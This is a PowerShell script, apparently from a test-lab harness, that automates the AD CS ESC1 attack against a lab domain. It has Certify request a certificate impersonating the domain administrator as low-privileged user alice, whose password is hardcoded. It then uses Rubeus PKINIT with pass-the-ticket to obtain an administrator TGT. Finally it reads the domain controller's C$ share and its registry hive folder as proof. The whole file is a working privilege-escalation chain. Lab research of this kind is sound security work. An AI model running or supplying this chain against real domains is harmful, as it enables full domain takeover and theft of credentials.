<#
W3-06-srv01-windows-esc1.ps1
Wave 3: the ESC1 chain from Windows (SRV01) with Certify 2.0 and Rubeus.

Path:
  1. Certify.exe request runs as LAB\alice through CreateProcessWithLogonW
     (Start-Process -Credential), because guestcontrol only gives a local
     Administrator token and the RPC enrollment must be alice's.
  2. Certify prints a base64 PFX (no password). Rubeus accept it directly.
  3. Rubeus asktgt as local Administrator: PKINIT does not need alice's token.
  4. Proof: klist, then read the DC's C$ share with the TGT in the logon session.

Everything runs inside one PowerShell process so the /ptt ticket lives long
enough to use.
#>

param(
    [string]$Mac,
    [string]$Template = 'ESC1-SAN',
    [string]$UserName = 'LAB\alice',
    [string]$Password = 'P@ssw0rd-alice',
    [string]$TargetUser = 'administrator',
    [string]$TargetUpn = 'administrator@lab.local',
    [string]$TargetSid = 'S-1-5-21-1111111111-2222222222-3333333333-500',
    [string]$Label = 'escfull'
)

$ErrorActionPreference = 'Continue'
$work = "C:\lab\w3\$Label"
New-Item -ItemType Directory -Force -Path $work | Out-Null
$transcript = "$work\attack-windows-raw.txt"
function T { param([string]$s) $s | Tee-Object -FilePath $transcript -Append }

"### ESC1 Windows transcript, label=$Label, $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $transcript -Encoding UTF8
T "host: $env:COMPUTERNAME, user running the harness: $env:USERNAME"

# ---------------------------------------------------------------- step 1 ---
T ''
T '########## 1. certificate request as LAB\alice (Certify 2.0) ##########'
$certifyCmd = "C:\tools\Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template $Template --upn $TargetUpn --sid $TargetSid --out-file $work\certify.txt"
T "`$ $certifyCmd"
$runner = @"
`$ErrorActionPreference = 'Continue'
& C:\tools\Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template $Template --upn $TargetUpn --sid $TargetSid --out-file $work\certify.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\certify.exit.txt
"@
Set-Content -Path "$work\run-certify.ps1" -Value $runner -Encoding ASCII
Remove-Item "$work\certify.exit.txt" -ErrorAction SilentlyContinue
$cred = New-Object System.Management.Automation.PSCredential(
    $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))
$proc = Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
    -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
    -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File',"$work\run-certify.ps1")
T "alice child process id=$($proc.Id) exit=$($proc.ExitCode)"

if (-not (Test-Path "$work\certify.txt")) { T 'FAIL: no Certify output'; exit 1 }
$certRaw = Get-Content "$work\certify.txt" -Raw
($certRaw -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{200,}$' }) -join "`n" | ForEach-Object { T $_ }
$b64 = ($certRaw -split "`r?`n" | Where-Object { $_ -match '^[A-Za-z0-9+/=]{400,}$' } | Select-Object -First 1)
if (-not $b64) { T 'FAIL: no base64 PFX in Certify output'; exit 1 }
T ("base64 PFX length = {0} characters" -f $b64.Length)
Set-Content -Path "$work\esc1-admin.b64" -Value $b64 -Encoding ASCII

# ---------------------------------------------------------------- step 2 ---
T ''
T '########## 2. PKINIT with Rubeus, TGT into this logon session ##########'
T "`$ Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:<base64 PFX> /getcredentials /ptt /nowrap"
$rubeusOut = & C:\tools\Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:$b64 /getcredentials /ptt /nowrap 2>&1
$rubeusOut | ForEach-Object { T "$_" }
T "[exit=$LASTEXITCODE]"

# ---------------------------------------------------------------- step 3 ---
T ''
T '########## 3. proof: klist and the DC C$ share ##########'
T '$ klist'
(klist 2>&1) | ForEach-Object { T "$_" }
T ''
T '$ dir \\dc01.lab.local\c$'
(dir \\dc01.lab.local\c$ 2>&1 | Select-Object -First 12 | ForEach-Object { $_.ToString() }) | ForEach-Object { T "$_" }
T ''
T '$ Get-ChildItem \\dc01.lab.local\c$\Windows\System32\config'
(Get-ChildItem \\dc01.lab.local\c$\Windows\System32\config -ErrorAction Continue |
    Select-Object Name, Length | Format-Table -AutoSize | Out-String) | ForEach-Object { T $_ }

T ''
T 'RESULT: WINDOWS_ESC1_DONE'
Get-Content $transcript | Write-Host
